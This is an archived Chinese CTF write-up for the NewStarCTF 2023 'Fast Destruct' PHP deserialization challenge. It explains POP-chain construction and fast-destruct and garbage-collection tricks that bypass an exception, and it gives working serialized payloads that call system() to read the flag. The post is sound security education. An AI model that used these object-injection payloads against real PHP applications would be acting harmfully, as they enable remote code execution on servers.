---
title: 【newstarctf2023】Fast Destruct
author: '214'
blog_name: 貳壹肆の博客
blog_url: https://www.214polaris.top/
source_url: https://www.214polaris.top/2023/10/31/newstarctf2023-fast-destruct
published_at: '2023-10-31'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- 反序列化
- pop 链
summary: 【newstarctf】 More Fast pop 链构造题目源码12345678910111213141516171819202122232425262728293031323334353637383940414243444546474849505152535455<?phphighlight_file(__FIL...
license: 版权归原作者所有
content_hash: sha256:9cd6623a0979c3ce0b851c99fd77ff56d84b6c8cffe7d18391b7dfd8e1781288
---

> **原文标题**：【newstarctf2023】Fast Destruct
> **作者 / 博客**：214（[貳壹肆の博客](https://www.214polaris.top/)）
> **原文链接**：<https://www.214polaris.top/2023/10/31/newstarctf2023-fast-destruct>
> **发布日期**：2023-10-31 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 【newstarctf】 More Fast pop 链构造

## 题目源码

```php
<?php
highlight_file(__FILE__);

class Start{
    public $errMsg;
    public function __destruct() {
        die($this->errMsg);
    }
}

class Pwn{
    public $obj;
    public function __invoke(){
        $this->obj->evil();
    }
    public function evil() {
        phpinfo();
    }
}

class Reverse{
    public $func;
    public function __get($var) {
        ($this->func)();
    }
}

class Web{
    public $func;
    public $var;
    public function evil() {
        if(!preg_match("/flag/i",$this->var)){
            ($this->func)($this->var);
        }else{
            echo "Not Flag";
        }
    }
}

class Crypto{
    public $obj;
    public function __toString() {
        $wel = $this->obj->good;
        return "NewStar";
    }
}

class Misc{
    public function evil() {
        echo "good job but nothing";
    }
}

$a = @unserialize($_POST['fast']);
throw new Exception("Nope");
```

## 解题思路

看到题目，在 Web 这个类里面才能 RCE，也就是说最后的 POP
 链要在 Web 结束，往前推发现 Pwn 类里有 evil 说明是由 Pwn 类到 Web 类。

触发 Pwn 类的__invoke()需要将 Pwn 类作为函数调用，可以看到Reverse类满足要求，所以是 Reverse 类到 Pwn 类。

Reverse类的 __get()方法需要访问一个不存在的属性，可以看到Crypto类满足条件，所以是Crypto类到 Reverse 类。

Crypto 类的__toString()在Start类的 die 函数中可以触发，说明是 Start 类到 Crypto 类。

所以这道题的 POP 链构造为：

```
Start::__destruct -> Crypto::__toString -> Reverse::__get -> Pwn::__invoke -> Web::evil
```

POP链构造很容易，构造 POP 链的代码为：

```php
<?php
highlight_file(__FILE__);

class Start{
    public $errMsg;
    public function __construct() {
       $this->errMsg = new Crypto();
    }
}

class Pwn{
    public $obj;
    public function __construct(){
        $this->obj = new Web();
    }
}

class Reverse{
    public $func;
    public function __construct() {
        $this->func = new Pwn();
    }
}

class Web{
    public $func = "cat";
    public $var = "fla''g";
}

class Crypto{
    public $obj;
    public function __construct() {
        $this->obj = new Reverse();
    }
}

$a = new Start();
echo serialize($a);
```

主要是如何将 Start 类的 __destruct 作为入口触发。这里要介绍一下 fast destruct 技术：

- 在 php 中，如果单独执行 unserialize 函数进行反序列化，那么反序列化后的对象的生命周期就会仅限于 unserialize 函数执行的生命周期，unserialize函数执行完毕，这个类就销毁了，此时就会调用 destruct。
- 如果将 unserialize 反序列化后的对象赋值给另一个变量，那么该对象的生命周期就会延长至该变量销毁为止。
- unserialize 过程中是逐字读取的，他会先把读取到的内容分配内存空间，在结束的时候统一调用。

以上三条意味着我们可以修改反序列化字符串的结构，当 unserialize 读到不正确的结构时会直接强制退出，这时 unserialize 执行结束，类销毁，会调用 destruct，对于已经分配好内存空间的类来说，就是提前调用了 destruct 。

fast destruct有两种方法：
序列化好后的结果为：

```
O:5:"Start":1:{s:6:"errMsg";O:6:"Crypto":1:{s:3:"obj";O:7:"Reverse":1:{s:4:"func";O:3:"Pwn":1:{s:3:"obj";O:3:"Web":2:{s:4:"func";s:6:"system";s:3:"var";s:11:"cat /fla''g";}}}}}
```

1. 修改序列化数字元素个数(O:5 -> O:6)：

```
O:6:"Start":1:{s:6:"errMsg";O:6:"Crypto":1:{s:3:"obj";O:7:"Reverse":1:{s:4:"func";O:3:"Pwn":1:{s:3:"obj";O:3:"Web":2:{s:4:"func";s:6:"system";s:3:"var";s:11:"cat /fla''g";}}}}}
```

2. 去掉序列化尾部 }:

```
O:5:"Start":1:{s:6:"errMsg";O:6:"Crypto":1:{s:3:"obj";O:7:"Reverse":1:{s:4:"func";O:3:"Pwn":1:{s:3:"obj";O:3:"Web":2:{s:4:"func";s:6:"system";s:3:"var";s:11:"cat /fla''g";
```

通过这两种方法均可拿到 flag：

![](./images/01.webp)

## 官方题解

官方题解给出了一个基于 GC 垃圾回收机制的绕过，PHP中 有垃圾回收机制，当触发垃圾回收机制时，则会自动调用 destruct 函数，触发垃圾回收机制的方法有：

- 源码中有 unset() 函数，可以直接销毁对象
- 当给对象赋值为 NULL 时，可以触发
- 当对象失去引用时，可以触发

官方的题解中，通过修改下标的方式，让已经分配好内存的对象失去引用

```php
$a = new Start();
$arr[0] = $a;
$arr[1] = NULL;
echo str_replace("i:0","i:1",serialize($arr));
```

结果为：

```
a:2:{i:1;O:5:"Start":1:{s:6:"errMsg";O:6:"Crypto":1:{s:3:"obj";O:7:"Reverse":1:{s:4:"func";O:3:"Pwn":1:{s:3:"obj";O:3:"Web":2:{s:4:"func";s:6:"system";s:3:"var";s:11:"cat /fl''ag";}}}}}i:1;N;}
```

这里 i:1 在后面会再次声明，前面那个对象失去引用，所以就出发了 destruct，这种方式可以绕过抛出异常，应用范围更广一些。
